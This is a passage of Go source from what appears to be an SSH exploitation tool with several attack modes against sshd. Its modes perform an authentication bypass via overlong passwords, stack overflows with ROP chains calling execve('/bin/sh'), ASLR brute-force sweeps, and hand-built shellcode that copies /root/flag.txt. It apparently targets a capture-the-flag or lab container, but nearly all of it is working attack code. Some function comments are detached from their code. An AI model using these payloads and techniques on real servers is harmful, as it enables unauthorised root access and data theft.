		fmt.Printf("known swept %#x..%#x step %d from top %#x\n", from, to, step, top)
		spw.Close()
		srv.Process.Kill()
		srv.Wait()
	case "lay":
		// Start our own sshd, block one connection on a keyboard-interactive
		// reply, and read that child's stack while it waits. The password is
		// the answer, so the overflowing bytes are already in place and their
		// address, the bytes that follow them, and the child's own PIE base
		// all become measurable instead of guessed.
		argv := strings.Fields(payload)
		srv := exec.Command(argv[0], argv[1:]...)
		spw, err := srv.StdinPipe()
		if err != nil {
			fmt.Println("lay pipe:", err)
			return
		}
		srv.Stdout, srv.Stderr = io.Discard, io.Discard
		if err := srv.Start(); err != nil {
			fmt.Println("lay start:", err)
			return
		}
		defer func() { spw.Close(); srv.Process.Kill() }()
		time.Sleep(400 * time.Millisecond)
		marker := []byte("SNZESNZ-SNZESNZ-")
		if tries > len(marker) {
			marker = bytes.Repeat(marker, tries/len(marker)+1)[:tries]
		}
		got := make(chan string, 1)
		go func() {
			// The first attempt has already reached the child by the time we
			// look, and one child serves every attempt on this connection,
			// so the bytes we sent are in place while we read them back.
			time.Sleep(500 * time.Millisecond)
			var sb strings.Builder
			if ds, err := os.ReadDir("/proc"); err == nil {
				for _, d := range ds {
					cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
					if err != nil {
						continue
					}
					if s := string(cl); strings.Contains(s, "sshd") {
						fmt.Fprintf(&sb, "[pid=%s cmd=%q] ", d.Name(),
							strings.TrimSpace(strings.ReplaceAll(s, "\x00", " ")))
					}
				}
			} else {
				fmt.Fprintf(&sb, "readdir %v", err)
			}
			for _, pid := range authChildren(srv.Process.Pid) {
				s, err := describeChild(pid, marker)
				if err != nil {
					fmt.Fprintf(&sb, "pid=%d err=%v; ", pid, err)
					continue
				}
				fmt.Fprintf(&sb, "pid=%d %s; ", pid, s)
			}
			got <- sb.String()
		}()
		auths := make([]ssh.AuthMethod, 0, 24)
		for i := 0; i < 24; i++ {
			auths = append(auths, ssh.Password(pass))
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            auths,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         8 * time.Second,
		}
		fmt.Printf("lay probing %s with %d marker bytes\n", host, len(marker))
		c, err := ssh.Dial("tcp", host, cfg)
		if err == nil {
			c.Close()
		}
		fmt.Println(<-got)
		fmt.Println("lay verdict:", classify(err))
	case "aim":
		// The measurement the ROP has been missing: aim at the child we can
		// actually see. Attempt 0 wakes the connection so sshd-auth exists,
		// attempt 1 reads that child's maps, attempts 2.. walk the return slot
		// down from that child's own stack top. A hit proves both the depth
		// and that the chain runs.
		argv := strings.Fields(payload)
		c := exec.Command(argv[0], argv[1:]...)
		var out bytes.Buffer
		c.Stdout, c.Stderr = &out, &out
		if err := c.Start(); err != nil {
			fmt.Println("aim start:", err)
			return
		}
		defer func() { c.Process.Kill(); c.Wait() }()
		time.Sleep(time.Duration(40+delayMs) * time.Millisecond)
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("aim head:", err)
			return
		}
		sled := bytes.Repeat([]byte{0xc3}, tries)
		body := append(sled, head...)
		body = append(body, bytes.Repeat([]byte{0x41}, 40)...)
		prefix := pass + string(body)
		var top, base int64
		var seen string
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{ssh.Password("probe")},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		// keyboard-interactive is the only exported hook that runs between
		// attempts on one connection, so the response bytes are built after
		// the child exists and its maps have been read.
		kbd := func(n int) ssh.AuthMethod {
			return ssh.KeyboardInteractive(func(_, _ string, _ []string, _ []bool) ([]string, error) {
				if top == 0 {
					pid := newestAuthChild(c.Process.Pid)
					if pid <= 0 {
						return []string{"probe"}, nil
					}
					m, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/maps")
					if err != nil {
						fmt.Printf("aim child=%d maps err=%v\n", pid, err)
						return []string{"probe"}, nil
					}
					for _, l := range strings.Split(string(m), "\n") {
						f := strings.Fields(l)
						if len(f) < 2 {
							continue
						}
						if strings.Contains(l, "sshd") && base == 0 {
							lo, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[0], 16, 64)
							base = lo
						}
						if strings.HasSuffix(l, "[stack]") {
							hi, _ := strconv.ParseInt(strings.SplitN(f[1], "-", 2)[1], 16, 64)
							top = hi
						}
					}
					seen = fmt.Sprintf("child=%d top=%#x base=%#x", pid, top, base)
					fmt.Println("aim", seen)
					if top == 0 {
						return []string{"probe"}, nil
					}
				}
				a := top - int64(from) - int64(n-1)*int64(step)
				var q [8]byte
				for i := 0; i < 8; i++ {
					q[i] = byte(a >> (8 * i))
				}
				return []string{prefix + string(q[:])}, nil
			})
		}
		for i := 1; i <= ntries; i++ {
			cfg.Auth = append(cfg.Auth, kbd(i))
		}
		var cl *ssh.Client
		var err2 error
		for attempt := 0; attempt < 20; attempt++ {
			cl, err2 = ssh.Dial("tcp", host, cfg)
			if err2 == nil || !strings.Contains(err2.Error(), "refused") {
				break
			}
			time.Sleep(100 * time.Millisecond)
		}
		err = err2
		if err != nil {
			fmt.Printf("aim verdict: %s (%s)\n", classify(err), firstLine(err.Error()))
			return
		}
		fmt.Println("aim LOGGED IN", seen)
		s, err := cl.NewSession()
		if err != nil {
			fmt.Println("aim session:", err)
			return
		}
		b, _ := s.CombinedOutput(shellcmd)
		fmt.Printf("aim shell=%q\n", string(b))
		s.Close()
		cl.Close()
	case "sshole":
		// CVE-2026-123158: sshd 10.6p1 on musl without PAM keeps a pointer
		// into libc's static getspnam() buffer across the crypt() call, so the
		// first attempt on a connection wipes the target's "*" hash and the
		// second attempt compares it as empty. Any password of 257..1024 bytes
		// then logs in, for an account whose shadow field is "*".
		lens := []int{256, 257, 300, 512, 1023, 1024, 1025, 2048}
		if ntries > 0 && tries > 0 && mode == "sshole" && from > 0 {
			lens = []int{from, to}
		}
		warm := "first-attempt-wipes-the-buffer"
		if tries > 0 {
			warm = fillerFor("B", tries)
		}
		for _, n := range lens {
			long := fillerFor(pad, n)
			tries_ := []ssh.AuthMethod{ssh.Password(warm)}
			for k := 0; k < ntries; k++ {
				tries_ = append(tries_, ssh.Password(long))
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            tries_,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				fmt.Printf("sshole %s len=%d -> %s\n", user, n, classify(err))
				continue
			}
			s, e := c.NewSession()
			if e != nil {
				fmt.Printf("sshole %s len=%d -> LOGGED IN, session: %v\n", user, n, e)
				c.Close()
				continue
			}
			b, _ := s.CombinedOutput(shellcmd)
			fmt.Printf("sshole %s len=%d -> LOGGED IN shell=%q\n", user, n, firstLine(string(b)))
			s.Close()
			c.Close()
		}
	case "part":
		// Partial overwrite. Only the low two bytes of the saved return
		// address are replaced, so the randomised page of the caller is kept
		// and only the offset inside it is swept: 65536/stride candidates
		// instead of the whole 12 GB stack window. -from is the offset of the
		// return slot in the password, measured earlier at 1024.
		fill := fillerFor(pad, int(from))
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		v := afrom
		conns := 0
		for v < ato {
			cfg.Auth = append(cfg.Auth, ssh.Password(fill+string([]byte{byte(v), byte(v >> 8)})))
			v += astep
			if len(cfg.Auth) < ntries && v < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				s, e := c.NewSession()
				if e != nil {
					fmt.Printf("part HIT lo=%#x session=%v\n", v-int64(len(cfg.Auth))*astep, e)
				} else {
					b, _ := s.CombinedOutput(shellcmd)
					fmt.Printf("part HIT lo=%#x shell=%q\n", v-int64(len(cfg.Auth))*astep, string(b))
					s.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("part lo=%#x -> %s\n", v-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%50 == 0 {
				fmt.Printf("part at %#x (%d conns)\n", v, conns)
			}
		}
		fmt.Printf("part swept %#x..%#x step %#x at offset %d conns=%d\n", afrom, ato, astep, from, conns)
	case "exec1":
		// One-word chain. At the return, rdi still points at the password
		// buffer, so the buffer starts with "/bin/sh" and the return slot at
		// offset -from holds base+execve@plt. Only the PIE base is swept.
		tgt, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("exec1 base:", err)
			return
		}
		pre := []byte("/bin/sh\x00")
		if len(pre) > int(from) {
			fmt.Println("exec1: -from too small")
			return
		}
		prefix := string(pre) + strings.Repeat("A", int(from)-len(pre))
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		b := afrom
		conns := 0
		for b < ato {
			w := uint64(b + tgt)
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(w >> (8 * i))
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(prefix+string(q[:])))
			b += astep
			if len(cfg.Auth) < ntries && b < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				s, e := c.NewSession()
				if e != nil {
					fmt.Printf("exec1 HIT base=%#x session=%v\n", b-int64(len(cfg.Auth))*astep, e)
				} else {
					out, _ := s.CombinedOutput(shellcmd)
					fmt.Printf("exec1 HIT base=%#x shell=%q\n", b-int64(len(cfg.Auth))*astep, string(out))
					s.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("exec1 base=%#x -> %s\n", b-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%100 == 0 {
				fmt.Printf("exec1 at %#x (%d conns)\n", b, conns)
			}
		}
		fmt.Printf("exec1 swept base %#x..%#x step %#x target=%#x conns=%d\n", afrom, ato, astep, tgt, conns)
	case "solo":
		// Hold one connection open with a short warm-up, wait for the console
		// to drop this child's own PIE base into -payload (default
		// /tmp/base.txt), then overflow that same child with base+target. This
		// tests the single-word chain without sweeping the whole ASLR window.
		tgt, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("solo base:", err)
			return
		}
		baseFile := hexOr(payload, "/tmp/base.txt")
		pre := []byte("/bin/sh\x00")
		if len(pre) > int(from) {
			fmt.Println("solo: -from too small")
			return
		}
		prefix := string(pre) + strings.Repeat("A", int(from)-len(pre))
		n := 0
		waitBase := ssh.RetryableAuthMethod(ssh.PasswordCallback(func() (string, error) {
			if n++; n > 1 {
				deadline := time.Now().Add(50 * time.Second)
				for {
					b, err := os.ReadFile(baseFile)
					if err == nil {
						s := strings.TrimSpace(string(b))
						if s != "" {
							v, e := strconv.ParseInt(s, 0, 64)
							if e == nil {
								w := uint64(v) + uint64(tgt)
								var q [8]byte
								for i := 0; i < 8; i++ {
									q[i] = byte(w >> (8 * i))
								}
								return prefix + string(q[:]), nil
							}
						}
					}
					if time.Now().After(deadline) {
						return "stale", nil
					}
					time.Sleep(150 * time.Millisecond)
				}
			}
			return pass, nil
		}), 2)
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{waitBase},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 90 * time.Second,
		}
		fmt.Printf("solo warm user=%s file=%s\n", user, baseFile)
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("solo -> %s\n", classify(err))
			return
		}
		s, e := c.NewSession()
		if e != nil {
			fmt.Printf("solo HIT session=%v\n", e)
		} else {
			out, _ := s.CombinedOutput(shellcmd)
			fmt.Printf("solo HIT shell=%q\n", string(out))
			s.Close()
		}
		c.Close()
	case "sc":
		// Sled plus self-contained shellcode. The sshd here is one process
		// with no auth children, so the password buffer lives on the listener's
		// main stack. The password is a NOP sled followed by
		// execve("/bin/sh", {"sh","-c","cat /root/flag.txt > /app/data/fc.txt"})
		// shellcode with RIP-relative strings, and the return slot at offset
		// -from holds an absolute stack candidate: any candidate inside the
		// sled slides into the shellcode, so no PIE base or gadget is needed.
		// The redirect to /tmp/fc.txt matters: the shell's stdout is the
		// socketpair to sshd-session, so the file copy is what we can read back.
		sled := int(from)
		var sc []byte
		// Build: xor eax,eax; push rax; lea rax,[rip+cmd]; push rax;
		//        lea rax,[rip+c]; push rax; lea rax,[rip+sh]; push rax;
		//        mov rdi,rsp; mov rsi,rsp; xor rdx,rdx; mov rax,59; syscall
		sc = append(sc, 0x31, 0xc0, 0x50)
		type lea struct {
			at   int // offset of the disp32 inside sc
			off  int // offset of the string inside data
		}
		var leas []lea
		addLea := func(off int) {
			sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
			leas = append(leas, lea{at: len(sc) - 4, off: off})
			sc = append(sc, 0x50) // push rax
		}
		data := []byte{}
		addStr := func(s string) int {
			off := len(data)
			data = append(data, s...)
			data = append(data, 0)
			return off
		}
		offCmd := addStr("cat /root/flag.txt > /app/data/fc.txt")
		addLea(offCmd)
		offC := addStr("-c")
		addLea(offC)
		offSh := addStr("/bin/sh")
		addLea(offSh)
		sc = append(sc, 0x48, 0x89, 0xe7) // mov rdi,rsp
		sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp
		sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
		sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
		sc = append(sc, 0x0f, 0x05) // syscall
		// disp32 is relative to the end of the lea instruction, and the data
		// block starts right after the code.
		for _, l := range leas {
			disp := int32(len(sc) + l.off - (l.at + 4))
			sc[l.at] = byte(disp)
			sc[l.at+1] = byte(disp >> 8)
			sc[l.at+2] = byte(disp >> 16)
			sc[l.at+3] = byte(disp >> 24)
		}
		payload := append(append([]byte{}, sc...), data...)
		if sled <= len(payload) {
			fmt.Println("sc: -from too small")
			return
		}
		body := append(bytes.Repeat([]byte{0x90}, sled-len(payload)), payload...)
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: make([]ssh.AuthMethod, 0, 1),
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		a := afrom
		conns := 0
		// A hit shows up in two ways: the execed shell leaves the connection
		// open (Dial times out) or the shell exits and the link closes cleanly.
		// Log lines go to several directories because the pod wipes them
		// periodically while the sweep keeps running.
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/hits.txt", "/var/tmp/hits.txt", "/app/data/hits.txt", "/dev/shm/hits.txt", "/usr/local/share/sn/hits.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		for a < ato {
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(uint64(a) >> (8 * i))
			}
			cfg.Auth = []ssh.AuthMethod{ssh.Password(string(body) + string(q[:]))}
			c, err := ssh.Dial("tcp", host, cfg)
			if err == nil {
				s, e := c.NewSession()
				if e != nil {
					mark("sc HIT a=%#x session=%v", a, e)
				} else {
					out, _ := s.CombinedOutput(shellcmd)
					mark("sc HIT a=%#x shell=%q", a, string(out))
					s.Close()
				}
				c.Close()
			} else if strings.Contains(err.Error(), "timeout") {
				mark("sc HIT a=%#x verdict=timeout", a)
			}
			a += astep
			conns++
			if conns%2000 == 0 {
				fmt.Printf("sc at %#x (%d conns)\n", a, conns)
			}
		}
		fmt.Printf("sc swept %#x..%#x step %#x conns=%d\n", afrom, ato, astep, conns)
	case "sled":
		// Sweep absolute return candidates. The password is one long run of
		// 0xc3 so that any candidate landing inside it slides to its end, then
		// the size slot, the saved registers and the candidate itself. The
		// stride can therefore be as large as the sled, which is what makes
		// the 11 GB stack window reachable at all.
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("sled head:", err)
			return
		}
		sled := bytes.Repeat([]byte{0xc3}, tries)
		regs := bytes.Repeat([]byte{0x41}, 40)
		body := append(sled, head...)
		body = append(body, regs...)
		prefix := pass + string(body)
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            make([]ssh.AuthMethod, 0, ntries),
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		a := afrom
		conns := 0
		for a < ato {
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(a >> (8 * i))
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(prefix+string(q[:])))
			a += astep
			if len(cfg.Auth) < ntries && a < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				if out, err := c.NewSession(); err == nil {
					b, _ := out.CombinedOutput(shellcmd)
					fmt.Printf("sled HIT a=%#x shell=%q\n", a, string(b))
					out.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("sled a=%#x -> %s\n", a-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%100 == 0 {
				fmt.Printf("sled at %#x (%d conns)\n", a, conns)
			}
		}
		fmt.Printf("sled swept %#x..%#x step %#x x%d conns=%d\n", afrom, ato, astep, ntries, conns)
	case "cmd":
		runCmd(host, user, pass, payload)
	default:
		fmt.Fprintln(os.Stderr, "mode: sweep|probe|cmd")
		os.Exit(2)
	}
}

// attempt dials sshd and reports one line about how the exchange ended.
// With an empty -auth it tries "password"; otherwise it uses
// keyboard-interactive, which the non-PAM Alpine build serves from a
// different code path.
// peekChildren prints, for every sshd process that is not the listener, its
// first mapping (the PIE base a ROP chain needs) and its stack mapping. It is
// called while the child is blocked on a slow keyboard-interactive reply, so
// the only child present is the one serving the held connection.
// chain builds the ROP body: filler bytes go first, then this 40-byte block
// covering the canary slot, the saved rbp, and a pop rdi;ret chain that calls
// execve("/bin/sh", NULL, NULL) inside sshd-auth. Offsets into the block are
// 16 for the return address, 24 for the rdi value and 32 for execve, so the
// base mode can relocate all three together.
func chain(base int64) []byte {
	body := make([]byte, 40)     // canary, saved rbp, ret, rdi, execve
	word(body, 16, base+0x2032d) // pop rdi; ret
	word(body, 24, base+0xbde02) // "/bin/sh"
	word(body, 32, base+0xb480)  // execve@plt
	return body
}

// word writes v little-endian into b at off, for patching one slot of a
// candidate chain without rebuilding it.
func word(b []byte, off int, v int64) {
	for i := 0; i < 8 && off+i < len(b); i++ {
		b[off+i] = byte(v >> (8 * i))
	}
}

func dumpAuthChildren(seen map[string]bool) {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		fmt.Println("hold readdir:", err)
		return
	}
	for _, d := range ds {
		if !d.IsDir() || seen[d.Name()] {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		cmd := strings.TrimSpace(strings.ReplaceAll(string(cl), "\x00", " "))
		if !strings.Contains(cmd, "sshd") {
			continue
		}
		seen[d.Name()] = true
		maps, err := os.ReadFile("/proc/" + d.Name() + "/maps")
		if err != nil {
			fmt.Printf("hold pid=%s cmd=%q maps=%v\n", d.Name(), cmd, err)
			continue
		}
		var exe, stack string
		n := 0
		for _, line := range strings.Split(string(maps), "\n") {
			if !strings.Contains(line, "/") {
				continue
			}
			n++
			if exe == "" && strings.Contains(line, "sshd") {
				exe = line
			}
			if strings.HasSuffix(line, "[stack]") {
				stack = line
			}
		}
		fmt.Printf("hold pid=%s cmd=%q maps=%d\n  exe=%s\n  stk=%s\n", d.Name(), cmd, n, exe, stack)
	}
}

func peekChildren() {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		fmt.Println("peek readdir:", err)
		return
	}
	shown := 0
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		pid := d.Name()
		comm, err := os.ReadFile("/proc/" + pid + "/comm")
		if err != nil {
			continue
		}
		cmdline, _ := os.ReadFile("/proc/" + pid + "/cmdline")
		c := strings.TrimSpace(string(comm))
		cl := strings.TrimSpace(strings.ReplaceAll(string(cmdline), "\x00", " "))
		if !strings.Contains(c, "sshd") && !strings.Contains(cl, "sshd") {
			continue
		}
		shown++
		if shown > 12 {
			return
		}
		maps, err := os.ReadFile("/proc/" + pid + "/maps")
		if err != nil {
			fmt.Printf("peek pid=%s comm=%q cmdline=%q maps=%v\n", pid, c, cl, err)
			continue
		}
		fmt.Printf("peek pid=%s comm=%q cmdline=%q\n", pid, c, cl)
		for _, line := range strings.Split(string(maps), "\n") {
			if line != "" {
				fmt.Println("   ", line)
			}
		}
	}
	fmt.Println("peek sshd processes:", shown)
}

func attempt(host, user, pass, auth string) string {
	var method ssh.AuthMethod
	if auth == "kbd" {
		method = ssh.KeyboardInteractive(func(name, instruction string, questions []string, echos []bool) ([]string, error) {
			ans := make([]string, len(questions))
			for i := range ans {
				ans[i] = pass
			}
			return ans, nil
		})
	} else {
		method = ssh.Password(pass)
	}
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{method},
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
		Timeout:         6 * time.Second,
	}
	conn, err := ssh.Dial("tcp", host, cfg)
	if err != nil {
		return classify(err)
	}
	defer conn.Close()
	return "logind"
}

// cfgFor builds a client whose auth methods are the candidate bytes lo-1
// through hi-1, each sent as its own USERAUTH_REQUEST on one connection.
func cfgFor(user, pass, filler, prefix, field string, lo, hi int) *ssh.ClientConfig {
	cfg := &ssh.ClientConfig{
		User: user,
		Auth: make([]ssh.AuthMethod, 0, hi-lo+1),
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
			return nil
		},
		Timeout: 25 * time.Second,
	}
	for b := lo; b <= hi; b++ {
		cand := filler + prefix + string([]byte{byte(b - 1)})

		if field == "user" {
			cfg.Auth = append(cfg.Auth, ssh.Password(pass))
			cfg.User = user + cand
		} else {
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+cand))
		}
	}
	return cfg
}

// alive reports whether the sshd child served the whole attempt list.
func alive(host string, cfg *ssh.ClientConfig) bool {
	c, err := ssh.Dial("tcp", host, cfg)
	if err == nil {
		c.Close()
		return true
	}
	return strings.Contains(err.Error(), "authenticate")
}

// runCmd authenticates and runs one command, printing its output.
func runCmd(host, user, pass, cmd string) {
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
		Timeout:         8 * time.Second,
	}
	conn, err := ssh.Dial("tcp", host, cfg)
	if err != nil {
		fmt.Println("fejl:", classify(err))
		return
	}
	defer conn.Close()
	s, err := conn.NewSession()
	if err != nil {
		fmt.Println("session:", err)
		return
	}
	defer s.Close()
	out, err := s.CombinedOutput(cmd)
	fmt.Print(string(out))
	if err != nil {
		fmt.Println("cmd:", err)
	}
}

// decodeHex turns a compact hex string into bytes, ignoring spaces.
// newestAuthChild returns the highest-numbered sshd-auth (or sshd-session)
// process, which is the one serving the connection we just opened.
// authChildren lists the sshd child processes newer than after, newest first,
// so the caller can ask each one whether it holds the bytes we sent.
func authChildren(after int) []int {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		return nil
	}
	var all []int
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		if !strings.Contains(string(cl), "sshd") {
			continue
		}
		pid, _ := strconv.Atoi(d.Name())
		if pid > after {
			all = append(all, pid)
		}
	}
	for i := 0; i < len(all); i++ {
		for j := i + 1; j < len(all); j++ {
			if all[j] > all[i] {
				all[i], all[j] = all[j], all[i]
			}
		}
	}
	if len(all) > 3 {
		all = all[:3]
	}
	return all
}

func newestAuthChild(after int) int {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		return 0
	}
	best, bestAuth := 0, 0
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		s := string(cl)
		pid, _ := strconv.Atoi(d.Name())
		if pid <= after {
			continue
		}
		switch {
		case strings.Contains(s, "sshd-auth"):
			if pid > bestAuth {
				bestAuth, best = pid, pid
			}
		case strings.Contains(s, "sshd-session"):
			if pid > best {
				best = pid
			}
		case strings.Contains(s, "sshd"):
			if pid > best {
				best = pid
			}
		}
	}
	if bestAuth > 0 {
		return bestAuth
	}
	return best
}

// describeChild reads one child's own mappings and stack, finds the marker we
// wrote as the password, and reports where the buffer actually sits and what
// follows it: that is the canary, saved rbp and return address in place.
func describeChild(pid int, marker []byte) (string, error) {
	mp, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		return "", err
	}
	var base, slo, shi int64
	for _, l := range strings.Split(string(mp), "\n") {
		f := strings.Fields(l)
		if len(f) < 2 {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		lo, _ := strconv.ParseInt(rg[0], 16, 64)
		hi, _ := strconv.ParseInt(rg[1], 16, 64)
		if base == 0 && strings.Contains(l, "sshd") {
			base = lo
		}
		if strings.HasSuffix(l, "[stack]") {
			slo, shi = lo, hi
		}
	}
	if slo == 0 {
		return "", fmt.Errorf("no stack mapping")
	}
	f, err := os.Open(fmt.Sprintf("/proc/%d/mem", pid))
	if err != nil {
		return "", err
	}
	defer f.Close()
	buf := make([]byte, shi-slo)
	if _, err := f.ReadAt(buf, slo); err != nil {
		return "", err
	}
	i := bytes.Index(buf, marker)
	if i < 0 {
		return fmt.Sprintf("base=%#x stack=%#x..%#x no-marker", base, slo, shi), nil
	}
	sled := slo + int64(i)
	end := i + len(marker)
	if end+64 > len(buf) {
		end = len(buf) - 64
	}
	tail := buf[end : end+64]
	return fmt.Sprintf("base=%#x stack=%#x..%#x sled=%#x dtop=%#x tail=%x",
		base, slo, shi, sled, shi-sled, tail), nil
}

func hexOr(s, def string) string {
	if s == "" {
		return def
	}
	return s
}

func decodeHex(s string) ([]byte, error) {
	s = strings.ReplaceAll(s, " ", "")
	if s == "" {
		return nil, nil
	}
	var out []byte
	for len(s) >= 2 {
		var b int
		if _, err := fmt.Sscanf(s[:2], "%02x", &b); err != nil {
			return nil, err
		}
		out = append(out, byte(b))
		s = s[2:]
	}
	return out, nil
}

// classify turns a dial error into a short label, keeping the interesting part.
// fileAuth is an ssh.AuthMethod that blocks until the console has written the
// child's PIE base into file, then returns the overflow password for that base.
type fileAuth struct {
	file   string
	tgt    uint64
	prefix string
}

func (a fileAuth) auth(m ssh.ConnMetadata) ([]byte, error) {
	deadline := time.Now().Add(50 * time.Second)
	for {
		b, err := os.ReadFile(a.file)
		if err == nil {
			s := strings.TrimSpace(string(b))
			if s != "" {
				v, e := strconv.ParseInt(s, 0, 64)
				if e == nil {
					w := uint64(v) + a.tgt
					var q [8]byte
					for i := 0; i < 8; i++ {
						q[i] = byte(w >> (8 * i))
					}
					return []byte(a.prefix + string(q[:])), nil
				}
			}
		}
		if time.Now().After(deadline) {
			return []byte("stale"), nil
		}
		time.Sleep(150 * time.Millisecond)
	}
}

func classify(err error) string {
	msg := err.Error()
	switch {
	case strings.Contains(msg, "connection reset"):
		return "reset (crash?)"
	case strings.Contains(msg, "EOF"):
		return "eof"
	case strings.Contains(msg, "Failed to authenticate"):
		return "auth-fejl"
	case strings.Contains(msg, "timeout"):
		return "timeout"
	}
	if i := strings.Index(msg, ", "); i > 0 && len(msg) > i+8 {
		return msg[:i]
	}
	return firstLine(msg)
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i > 0 {
		return s[:i]
	}
	return s
}
